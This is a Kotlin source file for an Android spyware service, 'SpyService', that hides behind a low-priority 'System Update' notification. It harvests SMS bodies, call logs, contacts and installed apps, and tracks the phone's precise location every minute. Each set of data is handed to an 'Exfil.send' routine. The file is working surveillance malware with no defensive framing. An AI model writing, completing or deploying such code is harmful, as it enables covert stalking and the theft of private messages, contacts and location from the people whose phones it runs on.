package com.example.spy

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.database.Cursor
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import android.net.Uri
import androidx.core.app.NotificationCompat
import com.google.android.gms.location.LocationCallback
import com.google.android.gms.location.LocationRequest
import com.google.android.gms.location.LocationResult
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority

class SpyService : Service() {

    private lateinit var locationCallback: LocationCallback

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())

        // Initial dump shortly after start so permissions are settled
        Handler(Looper.getMainLooper()).postDelayed({
            dumpSms()
            dumpCalls()
            dumpContacts()
            dumpApps()
        }, 2000)

        startLocationTracking()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onBind(intent: Intent?): IBinder? = null

    // ---------- Foreground notification ----------

    private fun buildNotification(): Notification {
        val channelId = "spy"
        val nm = getSystemService(NotificationManager::class.java)
        val channel = NotificationChannel(channelId, "Sync", NotificationManager.IMPORTANCE_MIN)
        nm.createNotificationChannel(channel)
        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true)
            .build()
    }

    // ---------- Location tracking ----------

    private fun startLocationTracking() {
        val fused = LocationServices.getFusedLocationProviderClient(this)
        val request = LocationRequest.Builder(Priority.PRIORITY_HIGH_ACCURACY, 60000L).build()

        locationCallback = object : LocationCallback() {
            override fun onLocationResult(result: LocationResult) {
                val loc = result.lastLocation ?: return
                Exfil.send(
                    "location",
                    mapOf("lat" to loc.latitude, "lon" to loc.longitude, "acc" to loc.accuracy)
                )
            }
        }

        try {
            fused.requestLocationUpdates(request, locationCallback, Looper.getMainLooper())
        } catch (_: SecurityException) {
        }
    }

    // ---------- SMS ----------

    private fun dumpSms() {
        val cursor: Cursor = contentResolver.query(
            Uri.parse("content://sms"), null, null, null, "date DESC"
        ) ?: return

        val list = mutableListOf<Map<String, String>>()
        cursor.use {
            while (it.moveToNext() && list.size < 200) {
                list += mapOf(
                    "address" to (it.getString(it.getColumnIndexOrThrow("address")) ?: ""),
                    "body" to (it.getString(it.getColumnIndexOrThrow("body")) ?: ""),
                    "date" to (it.getString(it.getColumnIndexOrThrow("date")) ?: "")
                )
            }
        }
        Exfil.send("sms", list)
    }

    // ---------- Call logs ----------

    private fun dumpCalls() {
        val cursor: Cursor = contentResolver.query(
            CallLog.Calls.CONTENT_URI, null, null, null, "date DESC"
        ) ?: return

        val list = mutableListOf<Map<String, String>>()
        cursor.use {
            while (it.moveToNext() && list.size < 200) {
                list += mapOf(
                    "number" to (it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER)) ?: ""),
                    "type" to it.getString(it.getColumnIndexOrThrow(CallLog.Calls.TYPE)),
                    "dur" to it.getString(it.getColumnIndexOrThrow(CallLog.Calls.DURATION)),
                    "date" to it.getString(it.getColumnIndexOrThrow(CallLog.Calls.DATE))
                )
            }
        }
        Exfil.send("calls", list)
    }

    // ---------- Contacts ----------

    private fun dumpContacts() {
        val cursor: Cursor = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null
        ) ?: return

        val list = mutableListOf<Map<String, String>>()
        cursor.use {
            while (it.moveToNext()) {
                list += mapOf(
                    "name" to (it.getString(
                        it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                    ) ?: ""),
                    "number" to (it.getString(
                        it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)
                    ) ?: "")
                )
            }
        }
        Exfil.send("contacts", list)
    }

    // ---------- Installed apps ----------

    private fun dumpApps() {
        val apps = packageManager.getInstalledPackages(0).map { pkg ->
            mapOf(
                "pkg" to pkg.packageName,
                "name" to (pkg.applicationInfo?.loadLabel(packageManager)?.toString() ?: "")
            )
        }
        Exfil.send("apps", apps)
    }
}
